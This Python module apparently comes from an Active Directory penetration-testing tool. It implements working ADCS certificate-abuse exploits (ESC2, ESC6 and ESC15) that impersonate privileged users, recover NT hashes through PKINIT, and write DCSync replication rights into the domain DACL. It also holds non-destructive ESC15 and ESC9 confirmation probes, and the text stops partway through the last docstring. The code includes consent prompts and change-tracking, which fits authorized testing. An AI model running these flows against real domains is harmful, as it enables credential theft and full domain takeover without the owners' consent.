"""ESC2, ESC5, ESC6, ESC13, ESC15 — enrollment-based exploitation flows."""

from __future__ import annotations

from adscan_core import prompt_events as _prompt_events

from adscan_internal.services.ledger_guard import ledger_or_warn

from pathlib import Path
from typing import Any, Optional

from adscan_internal import telemetry
from adscan_core.rich_output import print_info, print_success, print_warning
from adscan_internal.services.adcs.cert_request import (
    CertRequestConfig,
    _CR_DISP_UNDER_SUBMISSION,
    request_certificate_native,
)
from adscan_internal.services.adcs.cert_auth import (
    CertAuthConfig,
    authenticate_with_cert_native,
)
from adscan_internal.services.adcs.esc_types import EscConfig, EscResult
from adscan_core.rich_output import print_exception

# OID that makes a cert usable as an enrollment agent (ESC15 method B)
_ENROLLMENT_AGENT_OID = "1.3.6.1.4.1.311.20.2.1"

# OID that makes a cert usable for Schannel client authentication (ESC15 method
# A). On a schema-v1 EnrolleeSuppliesSubject template the CA honours this
# application policy supplied in the CSR, overriding the template's EKU for
# Schannel (but NOT for PKINIT — "Inconsistent Key Purpose"), so the issued cert
# authenticates over an LDAPS Schannel bind as the SAN UPN identity.
_CLIENT_AUTHENTICATION_OID = "1.3.6.1.5.5.7.3.2"

# Canary application-policy OIDs for the non-destructive ESC15 confirmation.
# Primary = Certificate Request Agent (enrollment agent): a legitimate schema-v1
# EnrolleeSuppliesSubject template certificate never carries it, so its presence
# in an issued cert is an unambiguous signal that the CA copied an injected
# application policy. The rest are fallbacks, used only when the template's own
# EKU already declares the primary (which would make the signal ambiguous).
_CONFIRM_CANARY_APPLICATION_POLICY_OIDS = (
    "1.3.6.1.4.1.311.20.2.1",  # Certificate Request Agent (enrollment agent)
    "1.3.6.1.4.1.311.10.3.4",  # Encrypting File System
    "1.3.6.1.4.1.311.10.3.12",  # Document Signing
)


def _select_confirm_canary_oid(template_eku_oids: Optional[list[str]]) -> str:
    """Pick a canary application-policy OID absent from the template's own EKU.

    The canary must be an OID the template cannot legitimately carry, so that
    finding it in the issued cert proves injection rather than a pre-existing
    EKU. Falls back through the candidate list if the primary is already in the
    template EKU, and returns the primary if (absurdly) all candidates are.
    """
    declared = {o.strip() for o in (template_eku_oids or []) if o and o.strip()}
    for oid in _CONFIRM_CANARY_APPLICATION_POLICY_OIDS:
        if oid not in declared:
            return oid
    return _CONFIRM_CANARY_APPLICATION_POLICY_OIDS[0]


def _output_dir(config: EscConfig, sub: str) -> Path:
    d = Path(config.workspace_dir or "/tmp") / "adcs" / sub
    d.mkdir(parents=True, exist_ok=True)
    return d


def _request_cfg(
    config: EscConfig,
    *,
    template: Optional[str] = None,
    upn: Optional[str] = None,
    on_behalf_of: Optional[str] = None,
    pfx_cred_path: Optional[str] = None,
    pfx_cred_pass: Optional[str] = None,
    application_policies: Optional[list[str]] = None,
) -> CertRequestConfig:
    _key_size = getattr(config, "min_key_size", None)
    return CertRequestConfig(
        domain=config.auth_domain,
        kdc_ip=config.auth_kdc,
        ca_host=config.ca_host,
        ca_name=config.ca_name,
        template=template or config.template or "",
        username=config.username,
        password=config.effective_secret,
        nt_hash=config.nt_hash,
        upn=upn,
        on_behalf_of=on_behalf_of,
        pfx_cred_path=pfx_cred_path,
        pfx_cred_pass=pfx_cred_pass,
        ca_fqdn=config.ca_fqdn,
        auth_domain=config.auth_domain,
        target_domain=config.domain,
        auth_kdc_ip=config.auth_kdc,
        target_kdc_ip=config.dc_ip,
        # Split-DC/DNS (issue #15): resolve the CA host via the separate AD DNS
        # server when configured; None -> the DC resolves (byte-identical).
        dns_server=config.dns_server,
        application_policies=application_policies,
        # Forward the workspace's fingerprinted lab provider so the cert
        # request failure panel can give lab-specific remediation hints
        # (GOAD: "vagrant up <ca_vm>") when applicable. None when the
        # operator is on a customer engagement / unknown lab.
        lab_provider=getattr(config.shell, "lab_provider", None) if config.shell is not None else None,
        # Any certificate this request obtains is a durable credential left in
        # the client's PKI, so the enrollment layer discloses it in the
        # environment-change ledger as soon as the CA issues it.
        ledger_shell=config.shell,
        ledger_domain=config.domain,
        ledger_technique=f"ADCSESC{config.esc}: certificate enrollment",
        **({} if _key_size is None else {"key_size": int(_key_size)}),
    )


async def _pkinit(
    config: EscConfig, pfx_path: Path, pfx_password: str, output_dir: Path
) -> EscResult:
    auth_cfg = CertAuthConfig(
        domain=config.domain,
        kdc_ip=config.dc_ip,
        pfx_path=pfx_path,
        pfx_password=pfx_password,
        username=config.target_upn.split("@")[0] if config.target_upn else None,
    )
    auth = await authenticate_with_cert_native(auth_cfg, output_dir)
    if not auth.success:
        if getattr(auth, "certificate_binding_refused", False):
            # The DC enforces strong certificate binding (KB5014754) and refused
            # the certificate mapping. An honest HARDENED positive control, not a
            # failed attempt — mirror the ESC15 confirm vocabulary (evidence
            # verdict "hardened"). Every enrollment ESC that converges on this
            # shared PKINIT seam inherits the honest surfacing.
            return EscResult(
                success=False,
                esc=config.esc,
                error=auth.error or "PKINIT refused by strong certificate binding",
                evidence={
                    "verdict": "hardened",
                    "certificate_binding_refused": True,
                    "reason": auth.error
                    or "the domain controller enforces strong certificate binding",
                },
            )
        return EscResult(
            success=False, esc=config.esc, error=auth.error or "PKINIT failed"
        )
    print_success(f"ESC{config.esc}: NT hash obtained")

    # Screenshot moment: ADCS ESC vulnerability confirmed exploitable end-to-end
    # (cert request -> PKINIT -> NT hash). Augments the print_success above.
    try:
        from adscan_core.rich_output_collection import (
            DiscoveryCard,
            print_discovery_card,
        )
        from adscan_core.output._state import mark_sensitive as _mark

        target_user = config.target_upn or (config.username or "principal")
        evidence_lines = [
            f"Cert issued by CA {config.ca_name or '?'} on {config.ca_host or '?'}",
            f"PKINIT to KDC {_mark(config.dc_ip or '?', 'ip')} succeeded",
        ]
        if auth.nt_hash:
            preview = (
                f"{auth.nt_hash[:8]}…{auth.nt_hash[-4:]}"
                if len(auth.nt_hash) > 12
                else auth.nt_hash
            )
            evidence_lines.append(f"NT: {_mark(preview, 'password')}")
        print_discovery_card(
            DiscoveryCard(
                severity="critical",
                headline=f"ADCS ESC{config.esc} EXPLOITED",
                target=_mark(str(target_user), "user"),
                evidence=tuple(evidence_lines),
                next_action=(
                    "Use the recovered NT hash for pass-the-hash, DCSync, or "
                    "lateral movement."
                ),
            )
        )
    except Exception as exc:  # pragma: no cover - presentation must never fail exploit
        telemetry.capture_exception(exc)
        print_exception(exception=exc)

    # Centralised compromise-event emission. Every ESC that ends in PKINIT
    # converges here, so this is the single point that:
    #   1. Stores the recovered credential in the workspace credential store.
    #   2. Emits ``user_credential_obtained`` so the attack-path orchestrator
    #      transitions the active step from ``attempted`` → ``success`` and
    #      hands the execution context off to the newly compromised user.
    # Without this, ESC handlers would each have to wire success
    # propagation manually — ESC handlers added in the future would inherit
    # the bug. Mirrors the cli/exploits.py:add_shadow_credentials path that
    # already does this for GenericAll-style compromises.
    _emit_pkinit_compromise(config, auth.nt_hash)

    return EscResult(
        success=True,
        esc=config.esc,
        nt_hash=auth.nt_hash,
        ccache_path=str(auth.ccache_path) if auth.ccache_path else None,
        pfx_path=str(pfx_path),
    )


def _emit_pkinit_compromise(config: EscConfig, nt_hash: str | None) -> None:
    """Store the credential and signal compromise to the orchestrator.

    Called at the single PTC convergence point so every ESC that recovers an
    NT hash triggers the same downstream events: credential store update,
    context handoff, and active-step success transition.
    """
    if not nt_hash:
        return
    shell = config.shell
    if shell is None:
        return  # lab harness without a shell — nothing to register

    target_principal = (
        (config.target_upn.split("@", 1)[0] if config.target_upn else "").strip()
        or (config.on_behalf_of.split("\\", 1)[-1] if config.on_behalf_of else "").strip()
        or config.target_account
        or config.username
    )
    if not target_principal:
        return

    try:
        if hasattr(shell, "add_credential"):
            shell.add_credential(
                config.domain,
                target_principal,
                nt_hash,
                prompt_for_user_privs_after=False,
                # Per-ESC provenance slug aligned with the attack_step_catalog
                # join key (``adcsesc1``..``adcsesc17``) so credential → attack
                # step → KB is a single join. The enrollment path knows exactly
                # which ESC/template it exploited via ``config.esc``.
                credential_origin=f"adcsesc{config.esc}",
            )
    except Exception as exc:  # noqa: BLE001
        telemetry.capture_exception(exc)
        print_exception(exception=exc)

    try:
        # Home of set_last_execution_outcome is ace_step_execution — the same
        # module backup_operators_escalation and adcs_exploitation import it
        # from. It was previously imported from attack_step_followups, which
        # does not define it, so every ESC enrolment printed an ImportError to
        # the operator and the follow-up outcome was never recorded. The
        # `no-name-in-module` suppression that came with the wrong path is
        # deliberately not carried over: it silenced the one check that would
        # have caught this.
        from adscan_internal.cli.ace_step_execution import (  # noqa: PLC0415
            set_last_execution_outcome,
        )

        set_last_execution_outcome(
            shell,
            {
                "key": "user_credential_obtained",
                "domain": config.domain,
                "target_domain": config.domain,
                "compromised_user": target_principal,
                "credential": nt_hash,
                "credential_type": "hash",
                "source_action": f"ADCSESC{config.esc}",
            },
        )
    except Exception as exc:  # noqa: BLE001
        telemetry.capture_exception(exc)
        print_exception(exception=exc)

    # Transition the active attack-path step to "success" directly.  ESC
    # handlers set the edge to "attempted" before calling run_esc_sync; the
    # orchestrator's outcome-handoff machinery only fires for ACE-framework
    # steps, so ESC handlers need an explicit update here.  Using the
    # active-step updater (not update_edge_status_by_labels) ensures the
    # attack-graph-runtime log line fires and the UI reflects the correct state.
    try:
        from adscan_internal.services.attack_graph_runtime_service import (
            update_active_step_status,
        )

        update_active_step_status(
            shell,
            domain=config.domain,
            status="success",
            notes={
                "compromised_user": target_principal,
                "source_action": f"ADCSESC{config.esc}",
            },
        )
    except Exception as exc:  # noqa: BLE001
        telemetry.capture_exception(exc)
        print_exception(exception=exc)


def _on_behalf_of_str(config: EscConfig) -> str:
    """Derive ``DOMAIN\\user`` string for ESC2/15 on-behalf-of phase."""
    target_user = config.on_behalf_of or (
        config.target_upn.split("@")[0]
        if "@" in config.target_upn
        else config.target_upn
    )
    if "\\" in target_user:
        return target_user
    return f"{config.domain.split('.')[0].upper()}\\{target_user}"


async def run_esc6(config: EscConfig) -> EscResult:
    """ESC6: CA has EDITF_ATTRIBUTESUBJECTALTNAME2 — request cert with arbitrary UPN."""
    out = _output_dir(config, "esc6")
    try:
        req = await request_certificate_native(
            _request_cfg(config, upn=config.target_upn), out
        )
    except Exception as exc:
        telemetry.capture_exception(exc)
        print_exception(exception=exc)
        return EscResult(success=False, esc=6, error=str(exc))
    if not req.success:
        return EscResult(success=False, esc=6, error=req.error or "cert request failed")
    return await _pkinit(config, req.pfx_path, req.pfx_password or "", out)


async def run_esc2(config: EscConfig) -> EscResult:
    """ESC2: enroll in Any-Purpose template — use as enrollment agent — on-behalf-of."""
    out = _output_dir(config, "esc2")
    # Phase 1: obtain enrollment agent cert from the Any-Purpose template
    try:
        req1 = await request_certificate_native(_request_cfg(config), out)
    except Exception as exc:
        telemetry.capture_exception(exc)
        print_exception(exception=exc)
        return EscResult(success=False, esc=2, error=str(exc))
    if not req1.success:
        return EscResult(
            success=False,
            esc=2,
            error=f"phase 1 cert request failed: {req1.error}"
            if req1.error
            else "phase 1 cert request failed",
        )

    print_info("ESC2: enrollment agent cert obtained, requesting on-behalf-of cert...")

    # Phase 2: use agent cert to enroll on behalf of target principal
    try:
        req2 = await request_certificate_native(
            _request_cfg(
                config,
                template="User",
                upn=config.target_upn,
                on_behalf_of=_on_behalf_of_str(config),
                pfx_cred_path=str(req1.pfx_path),
                pfx_cred_pass=req1.pfx_password or "",
            ),
            out,
        )
    except Exception as exc:
        telemetry.capture_exception(exc)
        print_exception(exception=exc)
        return EscResult(success=False, esc=2, error=str(exc))
    if not req2.success:
        return EscResult(
            success=False,
            esc=2,
            error=req2.error or "phase 2 on-behalf-of request failed",
        )
    return await _pkinit(config, req2.pfx_path, req2.pfx_password or "", out)


async def run_esc15(config: EscConfig) -> EscResult:
    """ESC15: inject enrollment-agent application policy OID — on-behalf-of."""
    out = _output_dir(config, "esc15")
    # Phase 1: enroll on vulnerable template with enrollment-agent app policy OID in CSR
    try:
        req1 = await request_certificate_native(
            _request_cfg(config, application_policies=[_ENROLLMENT_AGENT_OID]),
            out,
        )
    except Exception as exc:
        telemetry.capture_exception(exc)
        print_exception(exception=exc)
        return EscResult(success=False, esc=15, error=str(exc))
    if not req1.success:
        return EscResult(
            success=False,
            esc=15,
            error=f"phase 1 cert request failed: {req1.error}"
            if req1.error
            else "phase 1 cert request failed",
        )

    print_info(
        "ESC15: application-policy cert obtained, requesting on-behalf-of cert..."
    )

    # Phase 2: use that cert as enrollment agent, same as ESC2 phase 2
    try:
        req2 = await request_certificate_native(
            _request_cfg(
                config,
                template="User",
                upn=config.target_upn,
                on_behalf_of=_on_behalf_of_str(config),
                pfx_cred_path=str(req1.pfx_path),
                pfx_cred_pass=req1.pfx_password or "",
            ),
            out,
        )
    except Exception as exc:
        telemetry.capture_exception(exc)
        print_exception(exception=exc)
        return EscResult(success=False, esc=15, error=str(exc))
    if not req2.success:
        return EscResult(
            success=False,
            esc=15,
            error=req2.error or "phase 2 on-behalf-of request failed",
        )
    return await _pkinit(config, req2.pfx_path, req2.pfx_password or "", out)


async def run_esc15_schannel(config: EscConfig) -> EscResult:
    """ESC15 method A (Schannel / PassTheCert): inject Client Authentication.

    The one-certificate, one-template ESC15 route with the fewest dependencies
    (no enrollment agent, no second template). On the SAME schema-v1
    EnrolleeSuppliesSubject template it enrolls a certificate that injects the
    Client Authentication application policy OID and sets the SAN UPN to the
    privileged target, then authenticates that certificate over an **LDAPS
    Schannel bind (SASL EXTERNAL)** as the target (not PKINIT: the EKU stays
    Server Authentication, so PKINIT fails "Inconsistent Key Purpose"; the
    application-policy override applies only to Schannel). Bound as the target it
    performs the LDAP-level takeover: grant DCSync to the controlled enrolling
    principal, the canonical PassTheCert domain-takeover.

    LDAPS-only: when LDAPS is unavailable the Schannel bind cannot run, so this
    returns an honest data-gap failure and the caller falls back to method B.
    """
    # Consent BEFORE any enrollment. Method A ends in a write to the DOMAIN
    # object's DACL (replication rights for the controlled principal), which is
    # a durable directory change, so it passes the same opt-in gate as every
    # other such write: declined by default in an audit (unattended: refused),
    # pre-approved in a CTF. Declining is not a failure of the technique: the
    # caller falls back to method B, which changes no DACL.
    shell = getattr(config, "shell", None)
    if shell is not None:
        from adscan_internal.services.directory_change_consent import (  # noqa: PLC0415
            confirm_directory_change,
        )

        if not _prompt_events.ask_as("esc_enrollment.run_esc15_schannel", confirm_directory_change)(
            shell,
            "ESC15 method A grants replication rights on the domain object "
            "(reverted at cleanup). Proceed with this route?",
            check_id="step:adcsesc15",
        ):
            print_info(
                "ESC15 method A skipped: it would change the domain object's "
                "permissions and was not approved."
            )
            return EscResult(
                success=False,
                esc=15,
                error="schannel_grant_not_approved",
                evidence={"method": "schannel", "consent": "declined"},
            )

    out = _output_dir(config, "esc15_schannel")

    # Phase 1: enroll a client-authentication certificate for the target (SAN UPN).
    try:
        req = await request_certificate_native(
            _request_cfg(
                config,
                upn=config.target_upn,
                application_policies=[_CLIENT_AUTHENTICATION_OID],
            ),
            out,
        )
    except Exception as exc:
        telemetry.capture_exception(exc)
        print_exception(exception=exc)
        return EscResult(success=False, esc=15, error=str(exc))
    if not req.success or not req.pfx_path:
        return EscResult(
            success=False,
            esc=15,
            error=f"phase 1 cert request failed: {req.error}"
            if req.error
            else "phase 1 cert request failed",
        )

    print_info(
        "ESC15 method A: client-authentication certificate issued; binding to "
        "LDAPS over Schannel as the target identity (no PKINIT)."
    )

    # Phase 2: Schannel LDAPS bind as the target via the reusable native primitive.
    from adscan_internal.services.ldap_transport_service import (
        SchannelBindError,
        SchannelLdapsUnavailable,
        async_schannel_cert_bind,
    )

    posture_snapshot = None
    shell = config.shell
    if shell is not None:
        try:
            from adscan_internal.services.domain_posture import get_posture

            posture_snapshot = get_posture(
                getattr(shell, "domains_data", {}), domain=config.domain
            )
        except Exception:  # noqa: BLE001 — advisory only
            posture_snapshot = None

    try:
        client = await async_schannel_cert_bind(
            dc_ip=config.dc_ip,
            pfx_path=str(req.pfx_path),
            pfx_password=req.pfx_password or "",
            dc_fqdn=config.dc_fqdn,
            domain=config.domain,
            posture_snapshot=posture_snapshot,
        )
    except SchannelLdapsUnavailable as exc:
        # Method A is not possible here (LDAPS unavailable) — honest data gap so
        # the executor falls back to method B. NEVER a claim about the cert.
        return EscResult(
            success=False,
            esc=15,
            error=f"schannel_ldaps_unavailable: {exc}",
            evidence={"method": "schannel", "schannel_available": False},
        )
    except SchannelBindError as exc:
        # The domain controller did not accept the certificate over TLS. An
        # answer of the environment, and the caller falls back to the
        # on-behalf-of method and says so: no error banner on the terminal, the
        # traceback stays in the trace and debug files.
        telemetry.capture_exception(exc)
        print_exception(exception=exc, visible=False)
        return EscResult(
            success=False,
            esc=15,
            error=f"schannel bind failed: {exc}",
            evidence={"method": "schannel", "schannel_bind_failed": True},
        )

    # Phase 3: LDAP-level takeover — grant DCSync to the controlled principal.
    try:
        takeover = await _esc15_schannel_grant_dcsync(config, client)
    finally:
        try:
            await client.disconnect()
        except Exception:  # noqa: BLE001 — best-effort teardown
            pass
    return takeover


async def _esc15_schannel_grant_dcsync(config: EscConfig, client: Any) -> EscResult:
    """Grant DCSync to the controlled enrolling principal over the Schannel client.

    Bound as the privileged target, add the GetChanges/GetChangesAll ACEs the
    owned enrolling principal does not already hold to the domain object's DACL
    (``_esc15_grant_replication_rights_exact``). The ACE is a durable AD change, so it is
    recorded in the environment-change ledger and queued for verified removal
    at exit (``manual_required`` when no credential can remove it).
    """
    owned_user = (config.username or "").split("\\", 1)[-1].split("@", 1)[0].strip()
    if not owned_user:
        return EscResult(
            success=False,
            esc=15,
            error="ESC15 method A: no controlled principal to grant DCSync to",
            evidence={"method": "schannel"},
        )

    try:
        await client.get_ad_info()
    except Exception:  # noqa: BLE001 — the naming context falls back to the client tree
        pass

    owned_dn = await _resolve_dn_over_client(client, owned_user)
    if not owned_dn:
        return EscResult(
            success=False,
            esc=15,
            error=(
                "ESC15 method A: Schannel bind succeeded but the controlled "
                f"principal {owned_user!r} could not be resolved for the DCSync grant"
            ),
            evidence={"method": "schannel", "schannel_bind": "success"},
        )

    domain_dn = str(
        getattr(getattr(client, "_ldapinfo", None), "distinguishedName", "")
        or getattr(client, "_tree", "")
        or ""
    ).strip()
    ok, err, grant = await _esc15_grant_replication_rights_exact(client, owned_dn, domain_dn)
    if not ok:
        return EscResult(
            success=False,
            esc=15,
            error=f"ESC15 method A: DCSync grant failed: {err}",
            evidence={
                "method": "schannel",
                "schannel_bind": "success",
                "takeover": "dcsync_grant_failed",
            },
        )

    # Record the replication-rights grant (durable ACE on the DOMAIN object) the
    # same way the WriteDacl / Owns-on-domain peers do: a ``dacl_ace_added``
    # ledger record plus an entry in the ACL cleanup queue. At exit the cleanup
    # service removes the ACE and re-reads the DACL to confirm it is gone
    # (fail-closed without the trustee SID); the enrolling principal cannot edit
    # the domain DACL itself, so the revert escalates to a stored privileged
    # credential on access denied, and lands in ``manual_required`` with the
    # native removal command when none is available.
    # Only the entries this grant appended are recorded; replication rights the
    # principal already held were not written and are never removed.
    if grant is not None and grant.to_add:
        _register_esc15_dcsync_grant(
            config,
            owned_user=owned_user,
            domain_dn=domain_dn,
            trustee_sid=grant.trustee_sid,
            added_aces=grant.added_records,
            pre_trustee_aces=grant.pre_records,
        )

    print_success(
        f"ESC15 method A: DCSync granted to {owned_user} via Schannel "
        "(PassTheCert); the controlled principal can now replicate the domain."
    )
    return EscResult(
        success=True,
        esc=15,
        evidence={
            "method": "schannel",
            "schannel_bind": "success",
            "takeover": "dcsync_grant",
            "trustee": owned_user,
        },
    )


class _ReplicationGrant:
    """What the exact ESC15 replication grant appended, and the baseline."""

    def __init__(self, trustee_sid: str, to_add: tuple, pre: tuple) -> None:
        from adscan_internal.services import dacl_ace_identity as _ident  # noqa: PLC0415

        self.trustee_sid = trustee_sid
        self.to_add = to_add
        self.added_records = _ident.records_from_identities(to_add)
        self.pre_records = _ident.records_from_identities(pre)


async def _esc15_grant_replication_rights_exact(
    client: Any, owned_dn: str, domain_dn: str
) -> tuple[bool, Optional[str], Optional[_ReplicationGrant]]:
    """Append only the replication entries the principal does not already hold.

    Reads the domain head's DACL over the bound client, plans the grant with the
    exact-entry SSOT (``dacl_ace_identity.plan_grant``) and writes the DACL only
    when something is missing. Returns ``(ok, error, grant)``; ``grant.to_add``
    is empty when the principal already held both rights (no write, no record).
    """
    from winacl.dtyp.security_descriptor import SECURITY_DESCRIPTOR  # noqa: PLC0415

    from adscan_internal.services import dacl_ace_identity as _ident  # noqa: PLC0415
    from adscan_internal.services.ldap_transport_service import (  # noqa: PLC0415
        sd_flags_dacl_client_controls,
    )

    if not domain_dn:
        return False, "the domain's naming context is unknown", None
    trustee_sid = str(await _resolve_sid_over_client(client, owned_dn) or "").strip().upper()
    if not trustee_sid:
        return False, "the controlled principal's SID could not be read", None
    raw, err = await client.get_objectacl_by_dn(domain_dn)
    if err is not None or not raw:
        return False, f"the domain security descriptor could not be read: {err}", None
    sd = SECURITY_DESCRIPTOR.from_bytes(raw)
    if sd.Dacl is None:
        return False, "the domain security descriptor has no DACL", None
    plan = _ident.plan_grant(
        list(sd.Dacl.aces), _ident.wanted_identities(_ident.RIGHT_DCSYNC, trustee_sid)
    )
    grant = _ReplicationGrant(trustee_sid, plan.to_add, plan.pre_trustee_aces)
    if not plan.changes:
        return True, None, grant
    for identity in plan.to_add:
        sd.Dacl.aces.append(_ident.build_ace(identity))
    _, err = await client.modify(
        domain_dn,
        {"nTSecurityDescriptor": [("replace", sd.to_bytes())]},
        sd_flags_dacl_client_controls(),
    )
    if err is not None:
        return False, str(err), None
    return True, None, grant


def _register_esc15_dcsync_grant(
    config: EscConfig,
    *,
    owned_user: str,
    domain_dn: str,
    trustee_sid: Optional[str],
    added_aces: Optional[list[dict[str, Any]]] = None,
    pre_trustee_aces: Optional[list[dict[str, Any]]] = None,
) -> Optional[str]:
    """Record the ESC15 method A replication ACE for verified removal at exit."""
    shell = config.shell
    if shell is None:
        return None
    target_object = domain_dn or config.domain
    change_id: Optional[str] = None
    ledger = ledger_or_warn(shell)
    if ledger is not None:
        try:
            change_id = ledger.register_change(
                kind="dacl_ace_added",
                domain=config.domain,
                target=target_object,
                detail={
                    "target_domain": config.domain,
                    "target_object": target_object,
                    "target_dn": domain_dn or None,
                    "trustee": owned_user,
                    "trustee_sid": trustee_sid or "",
                    "rights_type": "dcsync",
                    "added_aces": list(added_aces or []),
                    "pre_trustee_aces": list(pre_trustee_aces or []),
                    "exec_username": owned_user,
                    "executor_username": owned_user,
                    "executor_auth_domain": config.domain,
                    "credential_lookup_domain": config.domain,
                    "technique": "ADCSESC15 method A",
                },
                method="ADCSESC15 Schannel LDAPS cert bind (replication rights grant)",
            )
        except Exception as exc:  # noqa: BLE001 - disclosure is best-effort
            telemetry.capture_exception(exc)
            print_exception(exception=exc)
    actions = getattr(shell, "acl_cleanup_actions", None)
    if isinstance(actions, list):
        actions.append(
            {
                "kind": "dacl_ace_added",
                "domain": config.domain,
                "target_domain": config.domain,
                "target": target_object,
                "target_dn": domain_dn or None,
                "exec_username": owned_user,
                "exec_password": config.effective_secret or "",
                "trustee": owned_user,
                "trustee_sid": trustee_sid or "",
                "rights_type": "dcsync",
                "added_aces": list(added_aces or []),
                "pre_trustee_aces": list(pre_trustee_aces or []),
                "_ledger_change_id": change_id,
            }
        )
    return change_id


async def _resolve_sid_over_client(client: Any, dn: Optional[str]) -> Optional[str]:
    """Read a principal's objectSid (string form) via a bound badldap client."""
    if not dn:
        return None
    try:
        async for obj, err in client.pagedsearch(
            "(objectClass=*)", attributes=["objectSid"], tree=dn
        ):
            if err is not None:
                break
            if not isinstance(obj, dict):
                continue
            attrs = obj.get("attributes") if isinstance(obj.get("attributes"), dict) else obj
            sid = attrs.get("objectSid")
            if isinstance(sid, (list, tuple)):
                sid = sid[0] if sid else None
            if sid:
                return str(sid)
    except Exception as exc:  # noqa: BLE001
        telemetry.capture_exception(exc)
        print_exception(exception=exc)
    return None


async def _resolve_dn_over_client(client: Any, sam_account_name: str) -> Optional[str]:
    """Resolve a principal's distinguishedName via a bound badldap client."""
    try:
        base_dn = getattr(client, "_tree", None) or ""
        query = f"(sAMAccountName={sam_account_name})"
        async for obj, err in client.pagedsearch(
            query, attributes=["distinguishedName"], tree=base_dn or None
        ):
            if err is not None:
                break
            if not isinstance(obj, dict):
                continue
            attrs = obj.get("attributes") if isinstance(obj.get("attributes"), dict) else obj
            dn = attrs.get("distinguishedName") or obj.get("objectName")
            if isinstance(dn, (list, tuple)):
                dn = dn[0] if dn else None
            if dn:
                return str(dn)
    except Exception as exc:  # noqa: BLE001
        telemetry.capture_exception(exc)
        print_exception(exception=exc)
    return None


async def confirm_esc15_vulnerable(
    config: EscConfig,
    *,
    template_eku_oids: Optional[list[str]] = None,
) -> EscResult:
    """Minimal, NON-DESTRUCTIVE ESC15 / EKUwu (CVE-2024-49019) confirmation.

    Proves whether the CA honours application-policy injection WITHOUT performing
    the domain takeover. It enrolls ONE certificate for the ENROLLING USER
    THEMSELVES (subject = self: no on-behalf-of, no SAN target, no privileged
    identity) with a canary application policy injected into the CSR, then
    inspects the ISSUED certificate for that canary:

    * canary present: the CA copied the injected application policy into the
      issued cert. CONFIRMED vulnerable (unpatched), HIGH.
    * canary absent (cert issued but the policy was stripped): the CA denies
      application-policy injection. PATCHED / hardened (an observed positive).
    * request denied (disposition is not "issued"): attempted, with an honest
      reason. Never a defensive-control claim.
    * request pends (manager approval): indeterminate (data gap).

    HARD SAFETY BOUNDARY: this path NEVER mints or uses a privileged identity.
    It never calls PKINIT, cert authentication, or on-behalf-of enrollment (none
    of those are imported or invoked here). The confirmation proves CA
    exploitability; it stops at the issued certificate. The issued cert is still
    a durable credential left in the client's PKI, so disclosure + revocation
    are inherited from ``request_certificate_native`` (the ``ledger_*`` fields on
    the request config); this runner adds no second disclosure.

    Args:
        config: ESC enrollment parameters (CA, template, enrolling credential).
        template_eku_oids: The vulnerable template's declared EKU OIDs, used only
            to pick a canary the template cannot already carry. Optional.

    Returns:
        An :class:`EscResult` whose ``evidence['verdict']`` is one of
        ``confirmed_vulnerable`` / ``hardened`` / ``attempted`` / ``indeterminate``.
        ``success`` is True ONLY for ``confirmed_vulnerable``.
    """
    out = _output_dir(config, "esc15_confirm")
    canary_oid = _select_confirm_canary_oid(template_eku_oids)

    # Subject = self. ``_request_cfg`` sets CN=<user>@<auth_domain>, and we pass
    # NEITHER ``upn`` (no SAN target) NOR ``on_behalf_of`` (no agent envelope),
    # so the request carries only the enrolling user's own subject.
    req_cfg = _request_cfg(config, application_policies=[canary_oid])

    print_info(
        "ESC15 confirmation: enrolling a self-subject certificate with a canary "
        "application policy (non-destructive: no privileged identity is minted)."
    )

    try:
        req = await request_certificate_native(req_cfg, out)
    except Exception as exc:
        telemetry.capture_exception(exc)
        print_exception(exception=exc)
        return EscResult(
            success=False,
            esc=15,
            error=str(exc),
            evidence={
                "verdict": "attempted",
                "confirm_only": True,
                "canary_oid": canary_oid,
                "reason": f"certificate request raised: {exc}",
            },
        )

    base_evidence = {
        "confirm_only": True,
        "canary_oid": canary_oid,
        "request_id": req.request_id,
        "disposition": req.disposition,
        "issued_eku_oids": list(req.issued_eku_oids),
        "issued_application_policy_oids": list(req.issued_application_policy_oids),
    }

    if not req.success:
        if req.disposition == _CR_DISP_UNDER_SUBMISSION:
            print_warning(
                "ESC15 confirmation indeterminate: the CA held the request for "
                "manager approval, so EKUwu can be neither confirmed nor ruled out."
            )
            return EscResult(
                success=False,
                esc=15,
                error=req.error or "request pending manager approval",
                evidence={
                    **base_evidence,
                    "verdict": "indeterminate",
                    "reason": "request pending manager approval (data gap)",
                },
            )
        print_warning(
            "ESC15 confirmation attempted: the CA did not issue the certificate."
        )
        return EscResult(
            success=False,
            esc=15,
            error=req.error or "certificate not issued",
            evidence={
                **base_evidence,
                "verdict": "attempted",
                "reason": req.error or "certificate not issued",
            },
        )

    # Issued: inspect the certificate for the canary application policy.
    if canary_oid in (req.issued_application_policy_oids or []):
        print_success(
            "ESC15 CONFIRMED (unpatched): the CA copied the injected application "
            "policy into the issued certificate (CVE-2024-49019 / EKUwu)."
        )
        return EscResult(
            success=True,
            esc=15,
            pfx_path=str(req.pfx_path) if req.pfx_path else None,
            evidence={
                **base_evidence,
                "verdict": "confirmed_vulnerable",
                "severity": "HIGH",
                "reason": (
                    "injected application-policy OID survived into the issued "
                    "certificate"
                ),
            },
        )

    print_success(
        "ESC15 not confirmed (hardened): the CA issued the certificate but "
        "stripped the injected application policy (CVE-2024-49019 patched)."
    )
    return EscResult(
        success=False,
        esc=15,
        pfx_path=str(req.pfx_path) if req.pfx_path else None,
        evidence={
            **base_evidence,
            "verdict": "hardened",
            "reason": (
                "injected application-policy OID was stripped from the issued "
                "certificate"
            ),
        },
    )


async def confirm_esc9_vulnerable(config: EscConfig) -> EscResult:
    """Minimal, NON-DESTRUCTIVE ESC9 / ESC10 behavioral canary (implicit-mapping probe).

    Proves whether the DC still honours the WEAK implicit (UPN-from-subject)
    certificate mapping a no-SID certificate relies on, WITHOUT the ESC9 takeover.
    It enrolls ONE certificate for the ENROLLING USER THEMSELVES (subject = self:
    no ``upn`` SAN target, no ``on_behalf_of`` agent envelope, no UPN swap, no
    shadow credentials, no impersonation) from the ESC9 NO_SECURITY_EXTENSION
    template, so the issued certificate carries NO SID security extension. It then
    PKINITs as self:

    * ``certificate_binding_refused`` (Kerberos error 66, KDC_ERR_CERTIFICATE_MISMATCH):
      the DC enforces strong certificate binding (KB5014754 Full) and refused the
      implicit mapping. HARDENED (an observed positive control).
    * PKINIT success: the DC honoured the implicit mapping of a no-SID certificate,
      so weak binding is confirmed present. CONFIRMED vulnerable, HIGH.
    * anything else (request denied / pending, a non-66 PKINIT failure, a clock-skew
